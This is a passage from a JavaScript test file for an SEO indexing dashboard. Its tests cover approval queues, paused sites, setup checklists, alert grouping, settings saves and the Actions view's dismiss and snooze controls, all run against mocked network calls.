  S.summary.sites.find((s) => s.site === "frenchyfab.com").table_at = "2026-11-30T14:00:00Z";
  await A.loadSite("frenchyfab.com");
  assert.equal(count(), 2, "asked again after a new upload");
  assert.equal(NET.calls.filter((c) => c.url === "/api/data/site/frenchyfab.com").pop().inm, '"t-frenchyfab.com"');
  assert.ok(NET.calls.filter((c) => c.url === "/api/data/site/frenchyfab.com").every((c) => c.at),
    "every site read names the version it wants (?at=table_at)");
});

test("the portfolio numbers agree on Analytics, Runs and Sites with a paused site", async () => {
  await reload((summary, state) => { state.settings.sites_disabled = { value: ["tenderatlas.shop"], updated_at: "2026-11-29T10:00:00Z" }; });
  const t = G.portfolioTotals(S.summary, { state: S.st });
  await go("#/overview");
  const f = app().querySelector(".funnel");
  assert.deepEqual([Number(f.getAttribute("data-urls")), Number(f.getAttribute("data-indexed"))], [t.urls, t.indexed]);
  await go("#/runs");
  assert.equal(app().querySelector("[data-totals]").getAttribute("data-totals"), `${t.urls}/${t.indexed}`);
  await go("#/sites");
  assert.match(text(), new RegExp(`${t.indexed.toLocaleString()} of ${t.urls.toLocaleString()} URLs indexed`));
  assert.match(text(), /tenderatlas\.shop/, "the footnote names the paused site");
});

test("copy: irregular plurals, no AUC outside its disclosure, keyboard-reachable crawl rows", async () => {
  assert.equal(A.plural(2, "search", "searches"), "2 searches");
  assert.equal(A.plural(1, "search", "searches"), "1 search");
  assert.ok(!/searchs/.test(pub("app.js")));
  await reload((summary) => {
    summary.model = { n: 900, indexed: 300, auc: 0.81, drivers: [{ feature: "inl_indexed", direction: "lowers" }, { feature: "thin", direction: "lowers" }] };
    summary.actions = [{ site: "frenchyfab.com", url: "https://frenchyfab.com/z/", title: "Z", action: "add_links", bucket: "UNKNOWN_TO_GOOGLE", p_now: 0.1, p_after: 0.4, anchor_status: "no_anchor",
      sources: [{ url: "https://frenchyfab.com/src/", title: "Source page" }] }];
    summary.sites.find((s) => s.site === "frenchyfab.com").crawl = { googlebot_7d: 30, bingbot_7d: 3, status_7d: { 200: 30 }, pages_fetched_30d: 10, pages_known: 20, last_day: "2026-11-29" };
  });
  await go("#/plan");
  const outside = app().children[0].children.filter((c) => c.tagName !== "DETAILS").map((c) => c.textContent).join(" ");
  assert.ok(!/AUC/.test(outside));
  assert.ok(!/Links from pages Google already indexes → lower/.test(text()), "a driver against the advice is left out");
  assert.match(text(), /Add a link from:.*Source page/);
  await go("#/crawl");
  const row = app().querySelector('tr[role="button"]');
  assert.equal(row.getAttribute("tabindex"), "0");
  await row.dispatch("keydown", { key: "Enter" });
  assert.equal(location.hash, "#/crawl?site=frenchyfab.com");
});

test("Connections: every setup kind has a fix line", async () => {
  const kinds = ["cache_purge", "indexnow_key", "wp_login", "gsc_access", "bing_access"];
  await reload((summary) => { summary.sites[3].setup = kinds.map((kind) => ({ kind, status: "missing", detail: "Not set up" })); });
  await go("#/connections");
  for (const k of kinds) {
    const block = app().querySelector(`[data-setup="${k}"]`);
    assert.ok(block, `${k} is listed`);
    assert.match(block.textContent, /How: \S+/);
  }
});

test("PR6: Connections shows the connection check's Google Analytics column, in plain words with its fix", async () => {
  await reload();
  const row = (site, ga4, extra = {}) => ({ site, google: "ok", bing: "ok", indexnow: "ok", wordpress: "login_ok", cf_analytics: "ok", cf_dns: "ok", ga4, detail: {}, fix: {}, ...extra });
  S.health = { checked_at: iso(Date.now() - 3600e3), mode: "online", sources: {}, sites: [
    row("frenchyfab.com", "ok"),
    row("signalroom.store", "no_property", { detail: { ga4: "The engine sees no Google Analytics property for this site" },
      fix: { ga4: "No GA4 property visible to the engine streams this site" } }),
    row("tenderatlas.shop", "error", { detail: { ga4: "Google Analytics could not be reached" }, fix: { ga4: "Google Analytics could not be read; the next daily run tries again." } })] };
  try {
    await go("#/connections");
    const card = (site) => app().querySelectorAll("article.qcard").find((a) => a.querySelector(".qcard-head").textContent.startsWith(site));
    const chip = (site) => card(site).querySelectorAll(".chip").find((c) => c.textContent.startsWith("Google Analytics: "));
    assert.ok(chip("frenchyfab.com"), "the column is shown");
    assert.deepEqual([chip("frenchyfab.com").textContent, chip("frenchyfab.com").className], ["Google Analytics: ok", "chip s-ok"]);
    assert.match(card("frenchyfab.com").textContent, /all working/);
    assert.deepEqual([chip("signalroom.store").textContent, chip("signalroom.store").className], ["Google Analytics: none found", "chip s-warn"]);
    assert.match(card("signalroom.store").textContent, /Google Analytics: The engine sees no Google Analytics property for this site\. Fix: No GA4 property/);
    assert.equal(chip("tenderatlas.shop").className, "chip s-bad");
  } finally { S.health = null; }
});

test("Pages: one site's table, with broken, conflict and owner-decision counts instead of one total", async () => {
  await reload();
  const n = NET.calls.length;
  const t = await go("#/pages?site=frenchyfab.com");
  assert.deepEqual(NET.calls.slice(n).filter((c) => c.url.startsWith("/api/data/site/")).map((c) => c.url), ["/api/data/site/frenchyfab.com"], "one table, not every site's");
  const tiles = app().querySelectorAll("button.kpi-tile").map((b) => b.textContent);
  assert.deepEqual(tiles, ["2Broken", "3Conflicts", "2Your decision"]);
  assert.match(t, /URLs/);
  await button("2Broken").click(); await settle();
  assert.equal(app().querySelectorAll("article.qcard").length, 2);
});

/* ------------------------------------------------------------------ review fixes */
const pruneRow = (id, site, status = "proposed") => ({ id, site, status, url: `https://${site}/${id}/`, action: "noindex", why: "Earns nothing." });
const toastText = () => (document.body.querySelector(".toast") || { textContent: "" }).textContent;
const lastSheet = () => document.body.querySelectorAll("dialog.sheet").pop();
const clearSheets = () => { for (const d of document.body.querySelectorAll("dialog.sheet")) d.remove(); };

test("UI-2: a bulk approval drawn before another device kept some pages sends only the ones still waiting", async () => {
  await reload((summary, state) => { state.prunes = ["k1", "k2", "w1", "w2"].map((id) => pruneRow(id, "frenchyfab.com")); });
  await go("#/prune?site=frenchyfab.com");
  const approve = button("Approve all 4");
  assert.ok(approve);
  for (const r of S.st.prunes) if (r.id.startsWith("k")) r.status = "rejected";      // the poll brought the other device's 'Keep'
  const before = posts("/api/prune").length;
  await approve.click(); await settle();
  assert.deepEqual(posts("/api/prune").slice(before).map((c) => c.body), [{ ids: ["w1", "w2"], action: "approve" }]);
  // Nothing left that can move: nothing is posted at all.
  for (const r of S.st.prunes) r.status = "rejected";
  const n = posts("/api/prune").length;
  await A.queueAct("prune", ["w1", "w2"], "approve");
  assert.equal(posts("/api/prune").length, n);
});

test("UI-2: Today's prune sheet left open never re-approves pages kept meanwhile", async () => {
  await reload((summary, state) => { state.prunes = ["k1", "k2", "w1"].map((id) => pruneRow(id, "frenchyfab.com")); });
  clearSheets();
  vm.runInThisContext("TodayUI").openPruneSheet("frenchyfab.com");
  const sheet = lastSheet();
  const confirm_ = sheet.querySelectorAll("button").find((b) => /^Approve 3 on frenchyfab\.com$/.test(b.textContent));
  assert.ok(confirm_, "the sheet offers the 3 waiting then");
  for (const r of S.st.prunes) if (r.id.startsWith("k")) r.status = "rejected";
  const before = posts("/api/prune").length;
  await confirm_.click(); await settle();
  assert.deepEqual(posts("/api/prune").slice(before).map((c) => c.body), [{ ids: ["w1"], action: "approve" }]);
});

test("UI-5: a paused site's prunes are counted nowhere as waiting, and Approve all leaves them out", async () => {
  await reload((summary, state) => {
    state.settings.sites_disabled = { value: ["mysticaldigits.com"], updated_at: "2026-11-30T09:00:00Z" };
    state.prunes = [...Array.from({ length: 60 }, (_, i) => pruneRow(`m${i}`, "mysticaldigits.com")),
      ...Array.from({ length: 3 }, (_, i) => pruneRow(`f${i}`, "frenchyfab.com"))];
  });
  await A.poll();
  assert.equal(document.getElementById("b-prune").textContent, "3");
  let t = await go("#/prune");
  assert.match(t, /3waiting for you/);
  assert.ok(button("Approve all 3"), "3 on live sites, not 63");
  assert.match(t, /mysticaldigits\.com: paused in Settings/);
  t = await go("#/prune?site=mysticaldigits.com");
  assert.equal(button("Approve all"), undefined, "no bulk approval on a paused site");
  await go("#/approvals?tab=prune");
  assert.match(text(), /Prune 3/);
});

test("UI-5: with more than 50 waiting, the button that opens the sheet carries the sheet's own count", async () => {
  await reload((summary, state) => {
    state.settings.sites_disabled = { value: ["mysticaldigits.com"], updated_at: "2026-11-30T09:00:00Z" };
    state.prunes = [...Array.from({ length: 30 }, (_, i) => pruneRow(`m${i}`, "mysticaldigits.com")),
      ...Array.from({ length: 55 }, (_, i) => pruneRow(`f${i}`, "frenchyfab.com"))];
  });
  await go("#/prune");
  const open = button("Approve all 55…");
  assert.ok(open);
  clearSheets();
  await open.click(); await settle();
  assert.match(lastSheet().textContent, /55 pages are waiting/);
  clearSheets();
});

test("UI-6: a bulk approval whose second slice fails says how many were not saved, never the success text", async () => {
  await reload((summary, state) => { state.prunes = Array.from({ length: 282 }, (_, i) => pruneRow(`p${i}`, "frenchyfab.com")); });
  let n = 0;
  NET.override["POST /api/prune"] = (body) => (++n === 1 ? json(200, { ok: true, changed: body.ids.length }) : json(503, { error: "D1 busy" }));
  try {
    await A.queueAct("prune", S.st.prunes.map((p) => p.id), "approve");
    assert.match(toastText(), /^Saved 200 of 282 pages; 82 not saved \(D1 busy\)\. Try again\.$/);
    n = 0;
    await reload((summary, state) => { state.prunes = Array.from({ length: 282 }, (_, i) => pruneRow(`p${i}`, "frenchyfab.com")); });
    clearSheets();
    vm.runInThisContext("TodayUI").openPruneSheet("frenchyfab.com");
    const sheet = lastSheet();
    await sheet.querySelectorAll("button").find((b) => /^Approve 282 on/.test(b.textContent)).click(); await settle();
    assert.match(toastText(), /^Approved 200 of 282; 82 not saved \(D1 busy\)\. Try again\.$/);
  } finally { delete NET.override["POST /api/prune"]; }
});

test("UI-3: 'Pause changes on this site' never drops a pause another device made since the page was drawn", async () => {
  await reload((summary, state) => { state.settings.writes_paused_sites = { value: [], updated_at: "2026-11-30T08:00:00.000Z" }; });
  await go("#/site/frenchyfab.com");
  const box = app().querySelector('input[name="writes_paused_sites"]');
  assert.ok(box);
  // The poll brings another device's pause on mysticaldigits.com; this page is not redrawn (its search box has focus).
  S.st.settings.writes_paused_sites = { value: ["mysticaldigits.com"], updated_at: "2026-11-30T09:00:00.000Z" };
  const before = posts("/api/settings").length;
  box.checked = true;
  await box.dispatch("change"); await settle();
  const sent = posts("/api/settings").slice(before).map((c) => c.body);
  assert.equal(sent.length, 1);
  assert.deepEqual(sent[0]._expected, { writes_paused_sites: "2026-11-30T08:00:00.000Z" }, "the version the page was drawn from: the server answers 409");
  assert.deepEqual(sent[0].writes_paused_sites, ["mysticaldigits.com", "frenchyfab.com"], "built from the current list, never the drawn one");
});

test("UI-4: Today's request card, the Approvals hub and #/requests never offer a page the prune queue takes out, and agree", async () => {
  let pruned;
  await reload((summary, state) => {
    pruned = summary.requests[0];
    state.prunes = [{ id: "x", site: pruned.site, url: pruned.url, status: "proposed", action: "noindex" }];
  });
  const card = G.needsYou(S.summary, S.st, null, Date.now()).find((c) => c.kind === "requests");
  const items = card ? card.items || [] : [];
  assert.ok(!items.some((r) => r.url === pruned.url), "Today's card leaves the pruned page out");
  assert.ok(!G.openRequests(S.summary, S.st, Date.now()).some((r) => r.url === pruned.url));
  assert.deepEqual(A.openRequests().map((r) => r.url), G.openRequests(S.summary, S.st, Date.now()).map((r) => r.url), "one list everywhere");
  await go("#/approvals?tab=requests");
  const n = G.openRequests(S.summary, S.st, Date.now()).length;
  assert.match(text(), new RegExp(`Requests ${n}`));
  if (card) assert.equal(card.count, n);
});

/* ------------------------------------------------------------------ 30 Nov night: what needs the owner, and the setup */
const nightData = (summary, state) => { const n = fixtures.night(); summary.sites = n.summary.sites; state.alerts = n.state.alerts; };

test("Today on the 30 Nov night: routine page changes are folded under 'Worth a look', and every count says the same", async () => {
  await reload(nightData);
  await A.poll();
  await go("#/");
  const cards = G.needsYou(S.summary, S.st, null, Date.now());
  const need = cards.filter((c) => !c.optional).length;
  const look = app().querySelector('details[data-section="look"]');
  assert.ok(look, "a 'Worth a look' section");
  assert.equal(look.open, false, "folded until opened");
  assert.match(look.querySelector("summary").textContent, /^Worth a look9no decision needed$/);
  assert.match(look.textContent, /each with little search traffic, that left Google or stopped being indexable/);
  const lookCards = look.querySelectorAll("article");
  assert.equal(lookCards.length, 9);
  assert.ok(lookCards.every((a) => /Pages (left Google|became blocked) on /.test(a.textContent) && a.className.includes("s-info")));
  const needs = document.getElementById("needs-h").parentNode;
  assert.equal(needs.querySelector(".chip").textContent, String(need), "the Needs you count");
  assert.equal(document.getElementById("b-today").textContent, String(need), "the tab bar's Today badge");
  assert.equal(app().querySelector(".verdict-text").textContent, `${need} things need you.`);
  assert.equal(document.getElementById("status-chip").textContent, `${need} need you`, "the header chip");
  const section = needs.parentNode;
  assert.ok(!section.children.filter((c) => c.tagName === "ARTICLE").some((a) => /Pages (left Google|became blocked)/.test(a.textContent)));
  assert.match(text(), /When you have a minute[\s\S]*Worth a look/, "after the optional cards");
  // A redirect is grouped whatever the page earns: it still needs a look ("Show all" opens Actions, which lists it).
  const all = app().querySelectorAll("a.btn").find((a) => /^Show all \d+ in Actions$/.test(a.textContent));
  assert.equal(all.getAttribute("href"), "#/actions");
  await go("#/actions?kind=alert");
  assert.ok(app().querySelectorAll("article").some((a) => /Pages now redirect on affiliatemarketingforsuccess\.com/.test(a.textContent)));
  await go("#/");
  // Opening it stays open when the page is drawn again.
  const folded = app().querySelector('details[data-section="look"]');
  folded.open = true;
  await folded.dispatch("toggle");
  await go("#/");
  assert.equal(app().querySelector('details[data-section="look"]').open, true);
  // Activity > Alerts still holds all 12 open alerts, in red while some need the owner.
  assert.equal(document.getElementById("b-alerts").textContent, "12");
  assert.ok(!document.getElementById("b-alerts").classList.contains("soft"));
});

test("Routine alerts alone: the Alerts chip and badge are calm while Today says all is good (review L3)", async () => {
  await reload((summary, state) => {
    nightData(summary, state);
    state.alerts = state.alerts.filter((a) => ["pages_dropped", "pages_blocked"].includes(a.kind));
    for (const s of summary.sites) s.setup = [];
  });
  await A.poll();
  await go("#/");
  const n = G.openAlerts(S.st).length;
  assert.equal(n, 9);
  assert.ok(!G.needsYou(S.summary, S.st, null, Date.now()).some((c) => c.kind === "alert" && !c.optional), "no alert needs the owner");
  assert.equal(document.getElementById("b-alerts").textContent, String(n));
  assert.ok(document.getElementById("b-alerts").classList.contains("soft"), "soft, not red");
  await go("#/alerts");
  const chip = app().querySelector("[data-count]");
  assert.deepEqual([chip.textContent, chip.className], [`${n} open`, "chip s-none"]);
  // One urgent alert makes them red again; a warning that is not routine makes the chip amber.
  S.st.alerts.push({ id: 90, site: "frenchyfab.com", kind: "content_shrank", severity: "warn", acked: 0, at: "2026-11-30T20:00:00Z", message: "1,800 to 300 words." });
  await go("#/alerts");
  assert.equal(app().querySelector("[data-count]").className, "chip s-warn");
  globalThis.renderChrome();
  assert.ok(!document.getElementById("b-alerts").classList.contains("soft"));
  S.st.alerts.push({ id: 91, site: "frenchyfab.com", kind: "became_blocked", severity: "high", acked: 0, at: "2026-11-30T20:00:00Z", message: "Earns clicks." });
  await go("#/alerts");
  assert.equal(app().querySelector("[data-count]").className, "chip s-bad");
});

test("The Setup card on the 30 Nov night: 2 one-time actions, one line each, IndexNow marked optional", async () => {
  await reload(nightData);
  await go("#/actions?kind=setup");
  const card = app().querySelector('article[data-key="setup"]');
  assert.ok(card);
  assert.match(card.querySelector(".qcard-head").textContent, /^Setup: 2 one-time actions$/);
  const lines = card.querySelectorAll("li[data-action]");
  assert.deepEqual(lines.map((l) => l.getAttribute("data-action")), ["wp_login", "cache_purge", "indexnow_key"]);
  assert.deepEqual(lines.map((l) => l.textContent), ["WordPress application password for outdoormisting.com",
    "Add Cache Purge to the Cloudflare token (8 sites)", "IndexNow key file on 6 sitesoptional"]);
  assert.equal(card.querySelector("a.btn.primary").getAttribute("href"), "#/connections");
});

test("Connections on the 30 Nov night: 15 setup gaps are 3 actions, each with its sites and one fix", async () => {
  await reload(nightData);
  await go("#/connections");
  const setup = app().querySelector("#setup");
  assert.equal(setup.querySelector("h2").textContent, "Setup checklist: 2 actions, 1 optional");
  assert.deepEqual(setup.querySelectorAll("[data-setup]").map((b) => [b.getAttribute("data-setup"), b.getAttribute("data-needed")]),
    [["wp_login", "true"], ["cache_purge", "true"], ["indexnow_key", "false"]]);
  const cache = setup.querySelector('[data-setup="cache_purge"]').textContent;
  assert.match(cache, /Add Cache Purge to the Cloudflare token \(8 sites\)8 sites/);
  assert.match(cache, /One change covers all 8 sites\./);
  assert.match(cache, /How: Add Zone > Cache Purge to the Index Engine Cloudflare token/);
  assert.equal((cache.match(/How:/g) || []).length, 1, "one fix text for the action");
  assert.equal((cache.match(/Cloudflare refused/g) || []).length, 1, "the reason once, not once per site");
  assert.match(cache, /Missing on: .*gearuptofit\.com.*plantastichaven\.com/);
  const indexnow = setup.querySelector('[data-setup="indexnow_key"]').textContent;
  assert.match(indexnow, /optional/);
  assert.match(indexnow, /Bing already gets every URL through its own API/);
  assert.match(indexnow, /Yandex, Seznam and Naver/);
  assert.match(indexnow, /imagealchemy\.app: missing \(https:\/\/imagealchemy\.app\/<key>\.txt\)/);
  assert.ok(!/only within its daily allowance/.test(indexnow));
  assert.match(setup.querySelector('[data-setup="wp_login"]').textContent, /outdoormisting\.com\\credentials\.txt/);
});

test("Connections: onboarding in progress shows why each site waits, and one stuck for days is counted (review L1)", async () => {
  const waiting = (detail, since) => ({ kind: "gsc_access", status: "waiting", detail, fix: "Add the service account.", ...(since ? { since } : {}) });
  await reload((summary) => {
    for (const s of summary.sites) s.setup = [];
    summary.sites[0].setup = [waiting("Onboarding waiting: Google does not see the TXT record yet")];
    summary.sites[1].setup = [waiting("Onboarding waiting: Cloudflare did not answer (Timeout)")];
  });
  await go("#/connections");
  let block = app().querySelector('[data-setup="gsc_access"]');
  assert.equal(block.getAttribute("data-needed"), "false");
  assert.match(block.textContent, /gearuptofit\.com: in progress\. Onboarding waiting: Google does not see the TXT record yet/);
  assert.match(block.textContent, /affiliatemarketingforsuccess\.com: in progress\. Onboarding waiting: Cloudflare did not answer/);
  await reload((summary) => {
    for (const s of summary.sites) s.setup = [];
    summary.sites[0].setup = [waiting("Onboarding waiting: Google does not see the TXT record yet", new Date(Date.now() - 4 * 86400e3).toISOString())];
  });
  await go("#/connections");
  block = app().querySelector('[data-setup="gsc_access"]');
  assert.equal(block.getAttribute("data-needed"), "true");
  assert.match(block.textContent, /Why: Onboarding waiting: Google does not see the TXT record yet\./);
  assert.match(block.textContent, /Waiting 4 days on: gearuptofit\.com/);
  assert.match(app().querySelector("#setup h2").textContent, /^Setup checklist: 1 action$/);
});

test("Settings: 'Run without a console window' is on when never set, and a save never writes that default", async () => {
  await reload();
  await go("#/settings");
  const hidden = () => app().querySelector('input[name="run_hidden"]');
  assert.equal(hidden().checked, true, "on when the owner never set it");
  assert.match(text(), /closing that window, or clicking into it, stopped runs before/);
  assert.match(text(), /switches the task back to a console window by itself/);
  app().querySelector('input[name="links_per_site_per_day"]').value = "3";
  let before = posts("/api/settings").length;
  await button("Save settings").click(); await settle();
  assert.deepEqual(posts("/api/settings").slice(before).map((c) => c.body), [{ links_per_site_per_day: 3, _expected: { links_per_site_per_day: null } }]);
  await go("#/settings");
  hidden().checked = false;
  before = posts("/api/settings").length;
  await button("Save settings").click(); await settle();
  assert.deepEqual(posts("/api/settings").slice(before).map((c) => c.body), [{ run_hidden: false, _expected: { run_hidden: null } }]);
  await reload((summary, state) => { state.settings.run_hidden = { value: false, updated_at: "2026-11-30T20:00:00Z" }; });
  await go("#/settings");
  assert.equal(hidden().checked, false, "the owner's off switch is shown as off");
});

test("Alerts on the 30 Nov night: the routine page changes say 'Worth a look' and come after the warnings", async () => {
  await reload(nightData);
  await go("#/alerts");
  assert.equal(app().querySelector("[data-count]").getAttribute("data-count"), "12");
  const cards = app().querySelectorAll("article[data-kind]");
  const kinds = cards.map((a) => a.getAttribute("data-kind"));
  assert.deepEqual(kinds.slice(0, 3).sort(), ["engine_run_killed", "googlebot_missing", "pages_redirected"]);
  assert.deepEqual(kinds.slice(3), ["pages_dropped", "pages_blocked"]);
  for (const a of cards.slice(3)) assert.equal(a.querySelector(".qcard-head .chip").textContent, "Worth a look");
  for (const a of cards.slice(0, 3)) assert.equal(a.querySelector(".qcard-head .chip").textContent, "Warning");
  assert.equal(app().querySelector("[data-count]").className, "chip s-warn", "warnings that need a look: amber, not red");
});

/* ------------------------------------------------------------------ the Decision Center (#/actions) */
const AM = globalThis.ActionModel;
const cardEl = (key) => app().querySelector(`article[data-key="${key}"]`);

test("#/actions: every status tab with its count, the impact, effort, risk and freshness chips, and 'Revenue unknown'", async () => {
  await reload();
  const t = await go("#/actions");
  assert.equal(app().querySelector("h1").textContent, "Actions");
  const tabs = app().querySelectorAll(".ac-status button").map((b) => b.textContent.replace(/ [\d,]+$/, ""));
  assert.deepEqual(tabs, ["To decide", "In progress", "Applied", "Verified", "Reverted & closed"]);
  const m = AM.build(S.summary, S.st, Date.now());
  assert.equal(app().querySelector('.ac-status button[aria-pressed="true"]').textContent, `To decide ${m.counts.proposed}`);
  const first = app().querySelector("article.ac-card");
  for (const cls of ["ac-impact", "ac-effort", "ac-risk", "ac-fresh"]) assert.ok(first.querySelector(`.${cls}`), cls);
  assert.match(t, /Revenue unknown/);
  assert.ok(!/[$€£]\s?\d/.test(t), "no money without the owner's revenue data");
  for (const k of ["proposed", "approved", "applied", "verified", "closed"]) {
    await button(AM.STATUSES.find(([x]) => x === k)[1]).click(); await settle();
    assert.equal(app().querySelector('.ac-status button[aria-pressed="true"]').textContent.replace(/ [\d,]+$/, ""), AM.STATUSES.find(([x]) => x === k)[1]);
  }
  for (const r of ["#/approvals", "#/prune", "#/cleanups", "#/links", "#/requests", "#/fixes"]) assert.ok(await go(r), `${r} still renders`);
});

test("#/actions: a gearuptofit link is approved one id at a time and never in a bulk approval", async () => {
  await reload();
  await go("#/actions?kind=link");
  const strict = cardEl("link:gearuptofit.com");
  assert.ok(strict, "the strict site's links have their own card");
  assert.ok(!strict.querySelectorAll("button").some((b) => /^Approve all/.test(b.textContent)), "no Approve all on the strict site");
  const m = AM.build(S.summary, S.st, Date.now());
  assert.ok(!AM.bulkIds(m.cards, "link").some((id) => String(id).startsWith("g")), "gearuptofit ids are absent from the bulk ids");
  clearSheets();
  await button("Review each of 3", strict).click(); await settle();
  const sheet = lastSheet();
  assert.match(sheet.textContent, /Each change, one at a time/);
  const before = posts("/api/link").length;
  await sheet.querySelectorAll("button").find((b) => b.textContent === "Approve").click(); await settle();
  assert.deepEqual(posts("/api/link").slice(before).map((c) => c.body), [{ ids: ["g1"], action: "approve" }]);
  clearSheets();
});

test("#/actions: more than 50 prunes approve through the site-by-site sheet; a paused site cannot be approved", async () => {
  await reload((summary, state) => { state.settings.sites_disabled = { value: ["mysticaldigits.com"], updated_at: "2026-11-30T09:00:00Z" }; });
  await go("#/actions?kind=prune");
  clearSheets();
  const before = posts("/api/prune").length;
  await button("Approve all 282…", cardEl("prune:efficientgptprompts.com")).click(); await settle();
  assert.match(lastSheet().textContent, /Approve prunes/);
  assert.match(lastSheet().textContent, /More than 50 at once are approved one site at a time/);
  assert.equal(posts("/api/prune").length, before, "nothing is approved until the sheet is confirmed");
  clearSheets();
  const paused = cardEl("prune:mysticaldigits.com");
  const approve = paused.querySelectorAll("button").find((b) => /^Approve all/.test(b.textContent));
  assert.equal(approve.disabled, true);
  assert.match(paused.textContent, /mysticaldigits\.com is paused in Settings: resume it to approve/);
  await button("Approve all 3", cardEl("prune:micegoneguide.com")).click(); await settle();
  assert.deepEqual(posts("/api/prune").slice(before).map((c) => c.body), [{ ids: ["micegoneguide.com-0", "micegoneguide.com-1", "micegoneguide.com-2"], action: "approve" }]);
});

test("#/actions: an inspection 20 days old marks the card stale; the evidence sheet names its source and date", async () => {
  await reload((summary) => {
    for (const r of summary.requests) r.evidence_at = { inspection: new Date(Date.now() - 20 * 86400e3).toISOString(), audit: null, gsc: null, bing: null };
  });
  await go("#/actions?kind=request");
  const card = cardEl("requests");
  assert.ok(card.querySelector(".ac-fresh").classList.contains("stale"));
  assert.match(card.querySelector(".ac-fresh").textContent, /Google checked 20 d ago/);
  clearSheets();
  await button("Evidence", card).click(); await settle();
  assert.match(lastSheet().textContent, /Google inspection · /);
  assert.match(lastSheet().textContent, /Assumed 10% success rate; not measured yet./);
  clearSheets();
  await reload();
  await go("#/actions?kind=request");
  assert.ok(!cardEl("requests").querySelector(".ac-fresh").classList.contains("stale"));
});

test("#/actions?key= opens that card's evidence; Today's cards share the renderer and 'Show all' opens Actions", async () => {
  await reload();
  clearSheets();
  await go("#/actions?key=prune:mysticaldigits.com");
  await settle();
  assert.equal(S.view.__actions.open, "prune:mysticaldigits.com");
  assert.ok(lastSheet().querySelector('[data-evidence="prune:mysticaldigits.com"]'));
  clearSheets();
  await go("#/");
  const cards = G.needsYou(S.summary, S.st, null, Date.now());
  const need = cards.filter((c) => !c.optional);
  assert.equal(app().querySelector(".verdict-text").textContent, G.verdict(S.summary, S.st, Date.now(), cards).text);
  const drop = app().querySelector('article[data-key="site:traffic:google:plantastichaven.com"]');
  assert.ok(drop.classList.contains("ac-card") && drop.querySelector(".ac-impact"), "the Decision Center's card, compact");
  assert.equal(drop.querySelector(".ac-impact").textContent, "169 clicks/4 wks at stake · medium", "'high' needs a holdout");
  assert.ok(drop.querySelectorAll("button").some((b) => b.textContent === "Evidence"));
  const group = app().querySelector('article[data-key="site:collapse"]');
  assert.equal(group.querySelector(".ac-impact"), null, "a card for several sites has no single impact");
  assert.equal(app().querySelectorAll("a.btn").find((a) => /^Show all/.test(a.textContent)).textContent, `Show all ${need.length} in Actions`);
});

test("dismiss and snooze go to /api/action, hide the card, and Restore brings it back", async () => {
  await reload((summary) => {
    summary.sites.find((s) => s.site === "frenchyfab.com").opportunities = { close_to_top: 2, low_ctr: 0, long_tail: 0, gain: 30,
      top: [{ kind: "close_to_top", src: "google", url: "https://frenchyfab.com/b/", query: "bulldog", pos: 6, impr: 300, gain: 30 }] };
  });
  NET.override["POST /api/action"] = (body) => {
    const until = body.action === "snooze" ? new Date(Date.now() + body.days * 86400e3).toISOString() : null;
    const rest = (S.st.action_state || []).filter((a) => a.key !== body.key);
    return json(200, { ok: true, action_state: body.action === "restore" ? rest : [...rest, { key: body.key, site: body.site, status: body.action === "snooze" ? "snoozed" : "dismissed", until, updated_at: new Date().toISOString() }] });
  };
  try {
    await go("#/actions?kind=growth");
    const before = posts("/api/action").length;
    await button("Snooze 7 days", cardEl("opps:frenchyfab.com")).click(); await settle();
    assert.deepEqual(posts("/api/action").slice(before).map((c) => c.body), [{ key: "opps:frenchyfab.com", site: "frenchyfab.com", action: "snooze", days: 7 }]);
    assert.equal(cardEl("opps:frenchyfab.com"), null, "gone from To decide");
    await button("Reverted & closed").click(); await settle();
    const hidden = cardEl("opps:frenchyfab.com");
    assert.match(hidden.textContent, /Snoozed until/);
    await button("Restore", hidden).click(); await settle();
    assert.deepEqual(posts("/api/action").slice(-1)[0].body, { key: "opps:frenchyfab.com", site: "frenchyfab.com", action: "restore" });
    assert.equal(AM.build(S.summary, S.st, Date.now()).byKey.get("opps:frenchyfab.com").segment, "proposed");
    // Urgent cards have no dismiss or snooze at all.
    await go("#/actions");
    for (const a of app().querySelectorAll("article.ac-card").filter((x) => AM.build(S.summary, S.st, Date.now()).byKey.get(x.getAttribute("data-key"))?.tier === 0)) {
      assert.ok(!a.querySelectorAll("button").some((b) => /^(Dismiss|Snooze)/.test(b.textContent)));
    }
  } finally { delete NET.override["POST /api/action"]; }
});

/** An engine decision about one page, as engine/actioncards.py writes it. */
const pageDecision = (site, slug, extra = {}) => ({ id: `keywords:${site}:${slug}`, producer: "keywords", kind: "keyword", tier: 2, site,
  url: `https://${site}/${slug}/`, title: `3 pages compete for ${slug}`, why: "Several pages answer the same search.",
  evidence: [{ label: "Google search data", value: "3 pages", source: "gsc_search", at: iso(Date.now() - 86400e3), href: null }],
  impact: null, revenue: null, effort_minutes: 20, risk: "low", reversible: true, execution: "manual", queue_ids: [], href: null, owner_only: false, ...extra });
/** POST /api/action answered as functions/api/action.js does: the active rows after the write. */
const actionServer = (body) => {
  const until = body.action === "snooze" ? new Date(Date.now() + body.days * 86400e3).toISOString() : null;
  const rest = (S.st.action_state || []).filter((a) => a.key !== body.key);
  return json(200, { ok: true, action_state: body.action === "restore" ? rest : [...rest, { key: body.key, site: body.site, status: body.action === "snooze" ? "snoozed" : "dismissed", until, updated_at: new Date().toISOString() }] });
};

test("GR4: dismissing a decision about one page posts its key to /api/action and never ignores the page", async () => {
  await reload((summary) => { summary.decisions_schema = 1; summary.decisions = [pageDecision("frenchyfab.com", "bulldog-food")]; });
  NET.override["POST /api/action"] = actionServer;
  try {
    await go("#/actions?kind=keyword");
    const key = "keywords:frenchyfab.com:bulldog-food";
    const card = cardEl(key);
    assert.ok(card, "the decision has its card");
    assert.ok(!card.querySelectorAll("button").some((b) => /Ignore/.test(b.textContent)), "no page-level ignore on a decision card");
    const urls = posts("/api/url").length, actions = posts("/api/action").length;
    await button("Dismiss", card).click(); await settle();
    assert.deepEqual(posts("/api/action").slice(actions).map((c) => c.body), [{ key, site: "frenchyfab.com", action: "dismiss" }]);
    assert.equal(posts("/api/url").length, urls, "the page itself is left alone: its submissions go on");
    assert.equal(cardEl(key), null, "gone from To decide");
    assert.ok(!(S.st.url_state || []).some((u) => Number(u.ignored) === 1), "no page was ignored");
  } finally { delete NET.override["POST /api/action"]; }
});

test("WD3: a page's mark changed in place moves signature() and the Actions model at once, in the same minute", async () => {
  const site = "frenchyfab.com", url = `https://${site}/café/`, stored = new URL(url).toString();
  await reload((summary, state) => {
    summary.decisions_schema = 1; summary.decisions = [pageDecision(site, "thin", { url })];
    // Requested last week: its url_state row exists, so ignoring it later does not change how many rows there are.
